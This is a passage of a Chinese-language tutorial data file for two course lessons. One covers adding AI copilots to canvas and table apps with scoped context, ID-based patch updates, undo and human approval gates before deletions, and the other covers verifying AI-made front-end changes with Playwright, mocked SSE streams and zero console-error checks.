                        "plain": "要求 AI 只能针对具体节点编号下发新增、修改某几个字段的补丁指令，严禁整块替换重写整个页面。",
                        "analogy": "像老师用便利贴在你作业本第三题旁边写批注，绝不是撕掉你整页作业重新抄一遍。",
                    },
                    {
                        "term": "HITL 人工审批（Human-in-the-Loop）",
                        "plain": "在执行高危不可逆操作前强制把流程挂起，在页面上列出受影响的明细清单，必须人类点击确认才放行。",
                        "analogy": "就像银行大额转账前必须弹出刷脸/指纹确认窗，哪怕系统觉得再合理，没经主人点头一分钱也不能转。",
                    },
                    {
                        "term": "单步撤销栈（后悔药机制）",
                        "plain": "把 AI 对画布或表格做的每一次局部修改都记入本地历史栈，用户随时按 Ctrl+Z 就能一秒退回改之前。",
                        "analogy": "给副驾驶旁边配了个“一键复原键”，就算它贴歪了一张便利贴，一秒就能恢复原样。",
                    },
                ],
                "interactive_demo": {
                    "kind": "pipeline-sandbox-sim",
                    "title": "动手点一点：看副驾驶改画布与拦住误删的两种结局",
                    "subtitle": "切换两种做法，看界面是一路卡死崩溃还是丝滑通过",
                    "scenarios": [
                        {
                            "id": "sc-1",
                            "label": "往排好的白板里补一个节点",
                            "input_prompt": "用户刚手动对齐了 15 个流程图方块，顺手说：“帮我在支付节点旁补个风控框”",
                            "bad": {
                                "title": "踩坑裸奔做法",
                                "badge": "页面翻车",
                                "steps": [
                                    {"label": "第1步", "detail": "前端把整块画布几千行坐标和样式全塞给模型，烧光大半额度", "state": "ok"},
                                    {"label": "第2步", "detail": "模型偷懒吐出一整份新画布 JSON 回来，全量替换当前状态", "state": "warn"},
                                    {"label": "第3步翻车", "detail": "用户刚手动排了半小时的对齐位置、手绘连线和颜色全部被覆盖清零", "state": "fail"},
                                ],
                                "outcome": "风控框倒是加上了，用户的劳动成果瞬间人间蒸发，当场怒关网页。",
                            },
                            "good": {
                                "title": "稳妥前端护栏",
                                "badge": "丝滑体验",
                                "steps": [
                                    {"label": "第1步", "detail": "useCopilotReadable 只传选中的“支付节点 ID 与位置”，上下文瘦身 95%", "state": "ok"},
                                    {"label": "第2步", "detail": "AI 只返回一条 createShapes 增量补丁，精准挂在支付节点右侧", "state": "ok"},
                                    {"label": "第3步", "detail": "写入历史栈支持随时 Ctrl+Z 撤回，其余 15 个节点纹丝不动", "state": "ok"},
                                ],
                                "outcome": "响应飞快又精准，用户摆好的布局毫发无损，不满意还能一秒撤回。",
                            },
                        },
                        {
                            "id": "sc-2",
                            "label": "AI 判断有 6 条过期记录建议删掉",
                            "input_prompt": "用户随口问了一句：“表里哪些测试单没用了，帮我整理清理一下”",
                            "bad": {
                                "title": "踩坑裸奔做法",
                                "badge": "页面翻车",
                                "steps": [
                                    {"label": "第1步", "detail": "模型擅自把“整理清理”当成立刻执行删除，直接调用删除工具", "state": "ok"},
                                    {"label": "第2步", "detail": "前端没有任何拦截弹窗，静默把批量删除请求直接发往数据库", "state": "warn"},
                                    {"label": "第3步翻车", "detail": "其中夹着 2 条真实客户未结案单据被永久抹除，酿成生产 P0 事故", "state": "fail"},
                                ],
                                "outcome": "用户本意只是想先看看列表，结果重要业务数据直接被静默清空。",
                            },
                            "good": {
                                "title": "稳妥前端护栏",
                                "badge": "丝滑体验",
                                "steps": [
                                    {"label": "第1步", "detail": "deleteWorkspaceNodes 被归为高危工具，进入 useHumanInTheLoop 闸门", "state": "ok"},
                                    {"label": "第2步", "detail": "动作当场挂起，对话流原地弹出黄框审批卡列出这 6 条单号名称", "state": "ok"},
                                    {"label": "第3步", "detail": "用户眼尖发现 2 条不能删果断点“拒绝”，数据零损失；下次只删剩下 4 条", "state": "ok"},
                                ],
                                "outcome": "像大额转账确认一样兜住最后一道关，既有自动化效率又有 100% 安全感。",
                            },
                        },
                    ],
                },
                "diagram": {
                    "title": "一图看懂：副驾驶“瘦身感知 → 局部微调 → 危险闸门”闭环",
                    "caption": "前端只传选中区域精华给 AI；无害修改走按 ID 局部补丁且留后悔药，高危动作挂起等人点批准再执行。",
                    "mermaid": _block(r"""
                        flowchart TD
                            A["① 前端只传选中编号和标题（上下文瘦身）"] --> B["② AI 下发 AG-UI 协同动作"]
                            B --> C{"③ 这个动作有没有破坏风险?"}
                            C -->|"低风险·加个框/改句字"| D["④ 按 ID 局部 Patch + 记入撤销栈"]
                            C -->|"高风险·删除/群发/改权限"| E["⑤ 瞬间刹车，弹出 HITL 审批确认卡"]
                            E -->|"人类亲手点批准"| F["⑥ 回传 confirm，正式提交后端执行"]
                            E -->|"人类点拒绝"| G["⑦ 零改动安全退回，绝不擅自重试"]
                    """),
                },
                "real_cases": [
                    {
                        "title": "白板产品上线 AI 改图功能，用户手工摆好的排版一秒被抹平",
                        "scene": "在线流程图白板接入 AI 助手，希望用户说一句“把登录流程细化成三步”就能自动往图上扩充。",
                        "before": "研发直接把整个画布的状态 JSON 丢给大模型让它改完再整个替换回来。大模型不光经常丢掉角落里的注释便签，还把用户刚拖齐的坐标全打乱了。",
                        "after": "学 tldraw 改用原子工具指令：前端只共享选区 ID，AI 只能调 `createShapes` / `updateShapes` 按目标编号做局部增改，并接入画布撤回栈。",
                        "result": "延迟从 9 秒降到 1.8 秒，用户排好的节点 100% 保留，误改按 Ctrl+Z 立刻恢复。",
                    },
                    {
                        "title": "表格副驾驶误解“清理重复数据”，审批卡在最后一秒拦下 40 条误删",
                        "scene": "CRM 多维表助手支持根据自然语言帮运营查重和清理历史测试账号。",
                        "before": "初版没有接入人工审批闸门，模型一次把带有“测试”字样的客户备注当成测试号全部调接口删掉了，运维花了一下午翻备份恢复。",
                        "after": "用 CopilotKit 的 `useHumanInTheLoop` 把所有删除和批量修改包裹起来，弹窗明确写出“即将删除 40 条记录”并展示前几条名单，必须人点确定才调后端。",
                        "result": "再也没发生过静默误删事故，运营同事反而更敢放心让 AI 帮忙批量干活了。",
                    },
                ],
                "case_studies": [
                    {
                        "name": "CopilotKit 与 AG-UI 协议",
                        "repo_or_url": "https://github.com/CopilotKit/CopilotKit",
                        "problem": "副驾驶每次传全量页面状态太费钱太慢，且缺少遇到危险动作时让界面停下来等人类批复的标准机制。",
                        "solution": "基于 AG-UI 协议标准化双向状态和事件：`useCopilotReadable` 专门传瘦身过的选区上下文，`useHumanInTheLoop` 把危险工具卡在确认面板前。",
                        "takeaway": "上下文一定要裁剪再喂，更新一定走局部增量，删改大事必须等人点确认。",
                    },
                    {
                        "name": "tldraw（人机协同无限画布标杆）",
                        "repo_or_url": "https://github.com/tldraw/tldraw",
                        "problem": "人和 AI 在同一块画布上同时工作时，整图重写会瞬间把人刚拖拽好的布局覆盖掉。",
                        "solution": "只开放按具体元素 ID 局部修改的原子接口（updateShapes / createShapes），保障画布其余部分安全无恙且原生可撤销。",
                        "takeaway": "人机共画一块画布时，AI 只能拿手术刀改指定编号，严禁泼墨整张覆盖。",
                    },
                ],
                "when_to_use": {
                    "use_when": [
                        "流程图白板、多维表格、文档编辑器等需要人和 AI 协同编辑同一份画布的场景",
                        "AI 准备代表用户执行删除数据、群发邮件、修改权限或花钱下单等不可逆高危操作",
                        "希望用户说句话 AI 就能顺手改页面，但改错了随时能按 Ctrl+Z 吃后悔药",
                    ],
                    "avoid_when": [
                        "纯粹的只读知识问答助手，压根不会反向修改页面状态或触发写操作",
                        "给文字加个粗、展开侧边栏这种毫无风险的零成本动作，别动不动弹确认窗烦用户",
                    ],
                },
                "pitfall_compare": [
                    {
                        "bad": "每次操作都把整块画布几千行坐标塞给 AI，让它吐回一整份新画布替换",
                        "good": "只传当前选中的编号和标题，让 AI 下发按 `targetId` 局部增改的 Patch 补丁",
                        "why": "全量重写不仅反应慢、狂烧钱，还会把并发期间用户手工拖好的坐标瞬间覆盖清零。",
                    },
                    {
                        "bad": "AI 认为该清理数据或发通知时，前端直接静默把请求打给后端执行",
                        "good": "用 Human-in-the-Loop 把动作原地挂起，列出受影响清单让人点批准再执行",
                        "why": "模型幻觉或一句含糊指令随时可能闯大祸，人工审批闸门是不可绕过的最后底线。",
                    },
                ],
                "ai_playbook": {
                    "steps": [
                        "给共享给 AI 的上下文做大瘦身：只挑出选中元素的 ID、类型、业务标题和摘要，删掉一切样式像素垃圾。",
                        "规定所有改界面的工具只能按 `targetId` 增量增删改，并且一定推入本地撤回历史栈支持 Ctrl+Z。",
                        "盘点所有涉及删数据、发外信、花钱或改权限的工具，全部套上 `useHumanInTheLoop` 弹窗列清影响范围等人点批。",
                    ],
                    "prompt_title": "一键复制：为工作台接入副驾驶局部更新与高危人工审批的指令",
                    "prompt_template": _block(r"""
                        请遵循 CopilotKit / AG-UI 人机协同规范，为当前【画布/表格工作台】接入副驾驶能力：
                        1. 使用 `useCopilotReadable` 向 AI 暴露精简的工作区上下文（仅保留当前选中元素的 ID、标题和关键字段），坚决过滤掉无用的几何坐标和样式噪声；
                        2. 编写低风险局部更新工具：只能按 `targetId` 增量更新单个节点或追加新条目，绝对保留用户原有的手工排版，并接入本地 Undo 撤回栈；
                        3. 为【批量删除/外发邮件/修改权限】等高危不可逆操作接入 `useHumanInTheLoop`：当模型触发时自动暂停执行并在对话流原地渲染审批卡，清晰展示“即将影响几条数据及具体名称”；仅当用户亲手点击“批准执行”调用 `respond({ approved: true })` 后才提交后端，若点击拒绝则安全退回且禁止模型自动重试。
                    """),
                },
            },
            "content_markdown": _block(r"""
                ### 1. 上下文先瘦身，别把几万行画布像素都喂给 AI
                让 AI 做坐在一旁的副驾驶，并不意味着把整张白板的历史和几万个坐标点全塞过去——那样既贵又容易让模型抓瞎。使用 **`useCopilotReadable` 只同步当前选中的编号、标题与关键属性**，上下文瘦身九成，副驾驶反而看一眼就能精准定位。

                ### 2. 低风险改动走“按 ID 局部微调”，严禁全图覆盖
                人机共画同一块画布时最怕互相踩脚。参考 **tldraw** 的协同铁律：低风险增改一律采用**按具体编号下发局部 Patch 补丁**，绝不让 AI 重新吐出整张画布覆盖你手工摆好的布局；同时每一步操作**必须记入撤销栈**，改歪了随时 `Ctrl+Z` 一秒撤回。

                ### 3. 高危动作装“大额转账确认闸”（HITL）
                查资料、起草草稿可以让副驾驶自己跑；但只要碰到**删记录、发对外通知、调权限或扣费**，必须用 **`useHumanInTheLoop` 原地刹车挂起执行**，把影响明细摆在卡片上等人类亲自点确认再放行——这是上线兜底的安全铁门。
            """),
            "code_examples": [
                {
                    "title": "对照看看：CopilotKit 拦住高危批量删除的人工审批卡",
                    "language": "typescript",
                    "code": _block(r"""
                        // src/components/DeleteNodesApproval.tsx
                        import { useHumanInTheLoop } from "@copilotkit/react-core";

                        export function DeleteNodesApproval({ onDeleteIds }: { onDeleteIds: (ids: string[]) => void }) {
                          useHumanInTheLoop({
                            name: "deleteWorkspaceNodes",
                            description: "批量删除画布上的指定节点（高危不可逆操作）",
                            parameters: [{ name: "ids", type: "string[]", description: "待删除节点 ID 列表", required: true }],
                            render: ({ args, status, respond }) => {
                              if (status !== "executing" || !respond) return <></>;
                              const ids = (args.ids as string[]) ?? [];
                              return (
                                <div className="rounded-lg border border-amber-500/40 bg-card p-3 text-sm">
                                  <p className="font-medium">⚠️ AI 请求删除 {ids.length} 个节点：{ids.join(", ")}</p>
                                  <div className="mt-2 flex gap-2">
                                    <button type="button" onClick={() => { onDeleteIds(ids); respond({ approved: true }); }} className="rounded bg-destructive px-2.5 py-1 text-xs text-white">批准删除</button>
                                    <button type="button" onClick={() => respond({ approved: false })} className="rounded border border-border px-2.5 py-1 text-xs">拒绝取消</button>
                                  </div>
                                </div>
                              );
                            },
                          });
                          return null;
                        }
                    """),
                    "explanation": "就像银行转账的人脸确认窗：一旦 AI 尝试调 deleteWorkspaceNodes，执行流会自动停住并在界面弹出橙色警告卡，只有人类亲手按下“批准删除”触发 respond 后，真正的数据删除才会发生。",
                }
            ],
            "hands_on_task": {
                "title": "给工作台装上“按号微调 + 高危确认闸门”副驾驶",
                "goal": "做到 AI 帮手改元素时不覆盖用户自己的排版，一旦涉及删改大事必须经人点击审批才放行。",
                "deliverable": "集成了瘦身上下文共享、局部 Patch 增改（含撤回）及 HITL 审批卡的副驾驶模块。",
                "checklist": [
                    "手动把节点 A 拖到新位置后，让副驾驶去改节点 B，节点 A 的位置毫发无损",
                    "触发批量删除指令时，请求当场停住并在页面弹出清清楚楚的受影响条目清单卡",
                    "点击“拒绝取消”后数据一根毛都没动，且 AI 收到拒绝反馈后乖乖收手不再偷偷重试",
                ],
            },
            "resources": [
                {
                    "title": "CopilotKit 开源框架仓库",
                    "url": "https://github.com/CopilotKit/CopilotKit",
                    "type": "repo",
                    "note": "React 生态主流副驾驶前端框架，提供共享状态与 Human-in-the-Loop 标准钩子。",
                },
                {
                    "title": "AG-UI 开放协议仓库",
                    "url": "https://github.com/ag-ui-protocol/ag-ui",
                    "type": "repo",
                    "note": "定义前后端 Agent 与界面之间流式事件、状态增量快照和工具审批的标准协议。",
                },
                {
                    "title": "tldraw 无限画布引擎仓库",
                    "url": "https://github.com/tldraw/tldraw",
                    "type": "repo",
                    "note": "学习画布引擎如何通过原子 Editor API 安全落地 AI 局部增量编辑。",
                },
            ],
            "builtin_quiz": [
                {
                    "question": "像 tldraw 这类人机协作画布，为什么严禁让 AI 每次都吐出一整份全画布 JSON 直接覆盖当前画面？",
                    "options": [
                        "因为 JSON 文件最大只能存 4KB",
                        "因为 React 禁止一次修改超过 10 个对象",
                        "因为局部补丁不需要调用任何函数",
                        "全量重写既慢又费额度，还会把用户刚手工摆好对齐的位置和连线瞬间清零覆盖",
                    ],
                    "correct_index": 3,
                    "explanation": "按具体节点 ID 下发局部增量补丁，才能让 AI 和人类安全地在同一块画布上接力干活而不互相抹掉成果。",
                },
                {
                    "question": "使用 CopilotKit 的 `useHumanInTheLoop` 拦截删除动作时，底层流程会在哪个瞬间才真正继续往下执行？",
                    "options": [
                        "大模型刚开始说出工具名字的瞬间",
                        "用户按 F5 刷新网页之后自动执行",
                        "用户在界面审批卡上点击按钮并触发 `respond(...)` 传回批准结果之后",
                        "后端数据库自己提前删除之后",
                    ],
                    "correct_index": 2,
                    "explanation": "HITL 的核心机制就是先挂起等待，必须等到人类点击明确按钮并调用 respond() 传回授权，流程才继续走下去。",
                },
                {
                    "question": "给副驾驶传页面上下文（`useCopilotReadable`）时，下面哪种做法是最典型的大忌？",
                    "options": [
                        "只传当下选中元素的编号、标题和关键业务属性",
                        "把整个页面所有历史撤销版本和几万行完整坐标点像素全量塞给模型",
                        "顺手过滤掉无关紧要的鼠标悬停临时字段",
                        "附上一句说明当前正在操作哪个视图面板",
                    ],
                    "correct_index": 1,
                    "explanation": "塞进成千上万行无关坐标和历史垃圾，只会让模型分心跑偏，同时让响应又慢又贵。",
                },
            ],
        },
        {
            "id": "fe-07-frontend-acceptance",
            "title": "浏览器自动化验收",
            "subtitle": "别信 AI 嘴上说“改好且构建通过”！派真机器人在真店里巡检点按钮，用假吐字零成本回归并盯死控制台红灯",
            "stage": "L4 · 验收与交付",
            "stage_order": 4,
            "difficulty": "intermediate",
            "estimated_minutes": 45,
            "tags": ["Playwright", "Playwright MCP", "E2E Testing", "SSE Mock", "Accessibility"],
            "prerequisites": ["fe-04-rich-content-ui"],
            "branch_outcome": "终局：交付安全不闪屏的 AI 问答产品",
            "summary": (
                "让 AI 改完网页，它最常说的一句假话就是“修改已完成，构建全部通过”，可你一进浏览器点按钮就白屏、换手机窄屏还溢出。"
                "这节课教你怎么派“真巡检机器人”去真实浏览器走一遍主流程、用零成本假吐字流做自动化回归，"
                "并且盯死控制台一盏红灯都不亮才算真正交付。"
            ),
            "visual_guide": {
                "analogy": {
                    "headline": "不能只听装修队嘴上喊“全装好了”，得派真巡检机器人在真店里逐个开关按一遍才敢开业",
                    "metaphor": (
                        "光跑通代码编译检查，就像只核对装修电工的进货发票清单——根本不知道灯开关装反了没有、厕所门会不会卡死！"
                        "Playwright MCP 就像雇来一位真机器人巡检员，亲自走进已经通电的真店铺（真实浏览器），"
                        "照着“发送”“停止”这些门牌名字实际按下去，换到窄走廊（手机屏幕）走两步，"
                        "眼睛死死盯着墙上的报警红灯（控制台 Console 报错），红灯一盏都不亮才准开门营业。"
                    ),
                    "pain_point": (
                        "AI 拍胸脯说构建 0 报错已经完美搞定，结果一打开网页就发现发送按钮被浮层盖住点不到、"
                        "点停止瞬间报错飙红，一换手机屏页面横向滚得一塌糊涂。"
                    ),
                },
                "glossary": [
                    {
                        "term": "Playwright MCP（真店巡检机器人）",
                        "plain": "让 AI 编程助手自己能打开真实浏览器，去点按钮、填输入框、切手机尺寸并查看报错日志的工具。",
                        "analogy": "就像给写代码的大厨配了一位专职试吃员，菜炒完必须自己端出去摆上桌试吃一口没问题，才算交差。",
                    },
                    {
                        "term": "无障碍树快照（门牌号清单）",
                        "plain": "浏览器直接把页面拆成“按钮叫发送”“输入框叫提问”这样带人话名字的结构化目录喂给 AI，既省流量又顺带揪出缺标签的按钮。",
                        "analogy": "机器人不用费劲拍高清照片猜哪里是门把手，直接拿一份“左边门牌：收银台；右边按钮：退出”的盲文导航单精准操作。",
                    },
                    {
                        "term": "Mock SSE（page.route 假吐字演习）",
                        "plain": "写自动化回归测试时不连烧钱又慢的真实大模型，而是用 Playwright 拦截请求，当场吐出一段提前写好的假流式分片。",
                        "analogy": "消防演习时不用真放把火烧房子，拉响演习警铃、释放无毒烟雾就能稳定把逃生路线演练一百遍。",
                    },
                    {
                        "term": "console.error / pageerror（店内故障报警灯）",
                        "plain": "网页在后台悄悄抛出的运行时崩溃和红字错误，很多表面看起来能打开的页面其实后台早已红灯闪烁。",
                        "analogy": "就像店里灯光看着亮堂，其实配电箱里面警报灯早就在嘀嘀闪红光，不查必出大事。",
                    },
                ],
                "interactive_demo": {
                    "kind": "pipeline-sandbox-sim",
                    "title": "动手点一点：听 AI 嘴说“改好了”和真机器人巡检到底差在哪",
                    "subtitle": "切换两种做法，看界面是一路卡死崩溃还是丝滑通过",
                    "scenarios": [
                        {
                            "id": "sc-1",
                            "label": "AI 改完界面直接汇报“构建通过”",
                            "input_prompt": "刚大幅修改了流式聊天弹窗和停止按钮逻辑，本地 build 没报 TypeScript 错",
                            "bad": {
                                "title": "踩坑裸奔做法",
                                "badge": "页面翻车",
                                "steps": [
                                    {"label": "第1步", "detail": "AI 只跑了一遍静态构建命令，看到 0 语法错误就喜滋滋宣布大功告成", "state": "ok"},
                                    {"label": "第2步", "detail": "压根没打开真浏览器点过一次发送，也没看手机竖屏排成啥样", "state": "warn"},
                                    {"label": "第3步翻车", "detail": "真用户一打开：遮罩层死死盖住按钮点不动，控制台狂飘空指针红字", "state": "fail"},
                                ],
                                "outcome": "刚上线十分钟就被用户群截图艾特“页面点不动了”，紧急回滚。",
                            },
                            "good": {
                                "title": "稳妥前端护栏",
                                "badge": "丝滑体验",
                                "steps": [
                                    {"label": "第1步", "detail": "强令 AI 用 Playwright MCP 启动真实浏览器，按按钮语义名实际走查主流程", "state": "ok"},
                                    {"label": "第2步", "detail": "顺手切到 375px 手机竖屏检查卡片和输入框有没有挤出边界", "state": "ok"},
                                    {"label": "第3步", "detail": "核对 console.error 与 pageerror 严格归零，截出实测证明才准汇报完成", "state": "ok"},
                                ],
                                "outcome": "弹窗遮挡和窄屏溢出在交付前就被 AI 自己发现并顺手修干净，一次上线稳稳通过。",
                            },
                        },
                        {
                            "id": "sc-2",
                            "label": "每次改代码自动回归“打字→点停止”",
                            "input_prompt": "团队每周都要发新版，需要每次提交代码都自动测试流式吐字和点停止是否正常",
                            "bad": {
                                "title": "踩坑裸奔做法",
                                "badge": "页面翻车",
                                "steps": [
                                    {"label": "第1步", "detail": "测试脚本每次都发真实请求连云端大模型，单次测试跑完要等两分钟", "state": "ok"},
                                    {"label": "第2步", "detail": "模型今天回答的字数和昨天不一样，测试断言天天随机失败飘红", "state": "warn"},
                                    {"label": "第3步翻车", "detail": "CI 跑一次烧好几块 API 费还老误报，团队最后干脆把自动化测试全删了", "state": "fail"},
                                ],
                                "outcome": "回归测试形同虚设，后来改出页面闪屏 Bug 直到客户投诉才发现。",
                            },
                            "good": {
                                "title": "稳妥前端护栏",
                                "badge": "丝滑体验",
                                "steps": [
                                    {"label": "第1步", "detail": "用 page.route('**/api/chat') 拦住接口，直接喂给浏览器一段写死的 Mock SSE 假流", "state": "ok"},
                                    {"label": "第2步", "detail": "用 getByRole / getByPlaceholder 精准点发送、看吐字、点停止并校验零报错", "state": "ok"},
                                    {"label": "第3步", "detail": "1 秒钟跑完所有边界测试，不花一分钱模型费且 100% 稳定必过", "state": "ok"},
                                ],
                                "outcome": "断网不配密钥也能随时秒跑整套回归防线，改任何代码都心里有底。",
                            },
                        },
                    ],
                },
                "diagram": {
                    "title": "一图看懂：AI 前端上线前的四道真浏览器巡检门",
                    "caption": "静态编译通过只是入场券，再用零成本假吐字流回归交互，最后靠 Playwright MCP 进真店巡检且红灯清零才允许交付。",
                    "mermaid": _block(r"""
                        flowchart TD
                            A["① 类型与打包构建通过（仅算入场券）"] --> B["② page.route 假吐字流（Mock SSE）秒级回归"]
                            B --> C["③ Playwright MCP 打开真浏览器实操点一遍"]
                            C --> D["④ 桌面 + 375px 手机宽走查无障碍与溢出"]
                            D --> E{"⑤ 控制台红灯是否全灭?"}
                            E -->|"console.error 与 pageerror 均为 0"| F["⑥ 验收通过，放心交付上线"]
                            E -->|"只要亮一盏红灯"| G["⑦ 打回让 AI 自己看着报错修好重测"]
                    """),
                },
                "real_cases": [
                    {
                        "title": "构建全绿合并上线，手机用户点“发送”却被浮层死死盖住",
                        "scene": "开发让 AI 改完响应式输入框并看到 `npm run build` 绿灯，直接合并发布了新版。",
                        "before": "桌面大屏看着没问题，但在 375px 手机屏上，底部的快捷提示条飘起来把“发送”按钮盖住了大半，用户根本点不中。",
                        "after": "在协作规矩里加上最后一条：改完页面必须用 Playwright MCP 跑一遍桌面端和 375px 移动端实操，确认按钮都能按语义角色点到才许汇报完成。",
                        "result": "AI 自己在模拟手机端一试就发现点不中，当场调整了层级和间距再重新验收通过。",
                    },
                    {
                        "title": "把直连真模型的 E2E 测试换成 Mock SSE，测试耗时从 90 秒降到 2 秒",
                        "scene": "团队原先在 CI 里接了真实大模型跑自动化回归测试，一改提示词测试就大面积误报。",
                        "before": "每跑一次流水线要等近两分钟、烧掉不少 API 额度，模型偶尔多换个句式回答就让正则匹配失败，同事们每天都在点重跑。",
                        "after": "用 Playwright 的 `page.route()` 拦截聊天请求，手写一段带文字分片和半截工具的模拟 SSE 响应流做回归。",
                        "result": "单次验收秒级出结果、零 Token 支出，还能精确稳定地复现“流到一半点停止”的极端场景。",
                    },
                ],
                "case_studies": [
                    {
                        "name": "Playwright MCP（微软官方浏览器巡检工具）",
                        "repo_or_url": "https://github.com/microsoft/playwright-mcp",
                        "problem": "AI 改完前端自己看不见浏览器里的遮挡冲突、点不动或后台报错，总是瞎汇报“搞定了”。",
                        "solution": "实时把真实浏览器页面拆成结构化的无障碍树清单（Accessibility Tree），让 AI 不用看重图片就能认准按钮名称亲自点击，顺便盯着 Console 红灯。",
                        "takeaway": "让 AI 改完页面先自己开门巡店走一遍，比人工肉眼一遍遍翻控制台靠谱十倍。",
                    },
                    {
                        "name": "Playwright（端到端自动化与网络拦截利器）",
                        "repo_or_url": "https://github.com/microsoft/playwright",
                        "problem": "前端回归测如果真调大模型接口，又慢又费钱，输出还每次随机漂移没法稳定断言。",
                        "solution": "用 `page.route()` 拦截发往模型的请求，在本地返回精确可控的 Mock SSE 假吐字流，零成本把打字、半截工具卡片和点停止全测一遍。",
                        "takeaway": "前端回归测的是界面会不会崩、按钮灵不灵，用假吐字演习既稳又不花一分钱。",
                    },
                ],
                "when_to_use": {
                    "use_when": [
                        "AI 刚大改完对话流、交互卡片、弹窗或手机端布局，准备交付合并前",
                        "想把“发送 → 流式打字 → 点停止 → 审批卡”固化进自动化测试，防止以后改坏",
                        "排查键盘切换焦点不通、按钮没起名等无障碍隐患和手机窄屏溢出",
                    ],
                    "avoid_when": [
                        "评测大模型回答写得专不专业、有没有幻觉（那是后端模型评测 Evals 的活，不归浏览器测试管）",
                        "只改了一句文案错别字或注释说明，没必要大动干戈跑全套端到端巡检",
                    ],
                },
                "pitfall_compare": [
                    {
                        "bad": "在自动化前端测试里直连真实大模型 API，靠模糊猜回复大概意思过关",
                        "good": "用 `page.route()` 拦下请求返回固定的模拟 SSE 分片与工具事件",
                        "why": "真实模型慢且每次回答都变，天天误报；假吐字演习零成本秒跑，还能精准复现半截断流等边界。",
                    },
                    {
                        "bad": "只看 AI 贴了一句 `npm run build` 构建通过就直接上线合并",
                        "good": "派 Playwright MCP 跑通真浏览器路径，确认桌面/手机端无溢出且控制台红灯为 0",
                        "why": "静态构建只查拼写和类型，弹窗挡按钮、点击没反应和运行时白屏只在真浏览器里才看得出来。",
                    },
                ],
                "ai_playbook": {
                    "steps": [
                        "要求 AI 编写 Playwright 测试时必须用 `page.route` 构造 Mock SSE 假流，一分钱真实大模型费都不许花。",
                        "规定测试定位按钮和输入框一律用 `getByRole` / `getByPlaceholder` 找人话标签，顺便逼出缺语义标签的问题。",
                        "每次让 AI 改完界面，最后一定要多加一句：“请先用 Playwright MCP 打开本地页面真点一遍并查完 Console 零报错再交差。”",
                    ],
                    "prompt_title": "一键复制：逼着 AI 先在真浏览器自测零报错再交付的标准指令",
                    "prompt_template": _block(r"""
                        先不要急着向我汇报“修改已完成”！请用真实浏览器把这次前端改动彻底验收一遍：
                        1. 编写 Playwright 用例 `e2e/chat-flow.spec.ts`，使用 `page.route('**/api/chat', ...)` 拦截请求并返回写死的模拟 SSE 文本流和工具分片（严禁消耗真实模型额度）；
                        2. 定位元素全部采用 `getByRole`、`getByLabel` 或 `getByPlaceholder` 等人话语义定位器（禁止依赖脆弱的 CSS 类名）；走通路径：输入提问 → 点发送 → 确认流式字正常出现不闪屏 → 点击“停止”立刻中断 → 校验 `console.error` 和 `pageerror` 均严格等于 0；
                        3. 请拉起 Playwright MCP 访问本地服务，分别在桌面宽屏和 375px 手机竖屏宽度亲自操作走查无遮挡溢出，最后把实测通过日志发给我看。
                    """),
                },
            },
            "content_markdown": _block(r"""
                ### 1. 构建通过不等于能用，得派机器人进真店巡检
                AI 最容易忽悠人的话就是“已改好，构建通过”。**编译只管拼写没错，查不出弹窗遮挡按钮、手机屏挤出界或点击白屏**。上线前必须让 **Playwright MCP 走进真实浏览器把核心交互点一遍**，同时盯着 `console.error` 与 `pageerror` **一盏故障红灯都不亮**才算过关。

                ### 2. 用“假吐字演习”（Mock SSE），零钱跑稳回归
                给聊天界面写自动化回归测试，**千万别在测试里直连收费又慢的真实大模型**——不仅跑得慢、烧钱，模型换个词测试就天天误报飘红。用 **`page.route()` 拦下接口喂一段固定 Mock SSE 分片**，不花一分钱就能一秒稳定复现打字、半截卡和点停止。

                ### 3. 按“按钮人话名字”找元素，顺便治好无障碍短板
                写自动化定位千万别死绑容易改动的样式类名，统一用 **`getByRole` 和 `getByPlaceholder` 按语义名称点按钮**。这就像贴好清楚的门牌号：**只要巡检机器人都找得到“发送”和“停止”按钮**，用键盘和读屏器的普通用户也一定操作顺畅。
            """),
            "code_examples": [
                {
                    "title": "对照看看：零成本 Mock SSE + 盯死红灯的 Playwright 验收脚本",
                    "language": "typescript",
                    "code": _block(r"""
                        // e2e/chat-flow.spec.ts
                        import { test, expect } from "@playwright/test";

                        test("流式回复与控制台零报错验收", async ({ page }) => {
                          const errors: string[] = [];
                          page.on("pageerror", (err) => errors.push(err.message));

                          await page.route("**/api/chat", async (route) => {
                            const body = 'data: {"type":"text-delta","delta":"你好，我是"}\n\n'
                              + 'data: {"type":"text-delta","delta":"AI 助手。"}\n\n';
                            await route.fulfill({ status: 200, contentType: "text/event-stream", body });
                          });

                          await page.goto("/");
                          await page.getByPlaceholder("输入问题").fill("测试连接");
                          await page.getByRole("button", { name: "发送" }).click();

                          await expect(page.getByText("你好，我是AI 助手。")).toBeVisible();
                          expect(errors).toEqual([]);
                        });
                    """),
                    "explanation": "这段脚本用 page.route 拦截接口当场演出一段丝滑打字流，全程不连真模型、不花一分钱；同时按人话按钮名点击，最后断言 pageerror 为空数组确保零崩溃。",
                }
            ],
            "hands_on_task": {
                "title": "跑通一份不花钱的 Mock SSE 浏览器巡检脚本",
                "goal": "不配真实大模型密钥也能一秒跑通聊天交互回归，确保桌面和手机屏无报错无遮挡。",
                "deliverable": "包含 Mock SSE 拦截、人话语义定位器与零报错断言的 Playwright 验收脚本。",
                "checklist": [
                    "使用 page.route 拦住流式接口，断网或不配 API Key 照样 100% 稳定跑通测试",
                    "全部采用 getByRole / getByLabel / getByPlaceholder 定位按钮输入框，没写脆弱 CSS 选择器",
                    "断言同时校验了页面正常显示内容与 pageerror / console.error 严格为零",
                ],
            },
            "resources": [
                {
                    "title": "Playwright MCP 官方仓库",
                    "url": "https://github.com/microsoft/playwright-mcp",
                    "type": "repo",
                    "note": "微软官方 MCP Server，让 AI 借结构化无障碍树在真实浏览器里自测页面。",
                },
                {
                    "title": "Playwright 官方仓库",
                    "url": "https://github.com/microsoft/playwright",
                    "type": "repo",
                    "note": "现代 Web 端到端自动化测试框架，内置强大的网络拦截与 Trace 回放。",
                },
                {
                    "title": "Playwright 网络拦截与 Mock 官方文档",
                    "url": "https://playwright.dev/docs/mock",
                    "type": "docs",
                    "note": "学习如何使用 page.route() 构造可控的流式与异常接口响应。",
                },
            ],
            "builtin_quiz": [
                {
                    "question": "在 Playwright 里给 AI 聊天页写自动化回归测试，为什么要用 `page.route()` 演 Mock SSE 假流，而不直接调收费的真实大模型？",
                    "options": [
                        "真模型太慢太费钱且每次回答都不一样容易误报；Mock SSE 零成本秒跑且能稳定复现半截流等极端场景",
                        "Playwright 规定绝对不允许测试里发任何网络请求",
                        "因为 Mock SSE 顺便能替你修好 Python 后端 Bug",
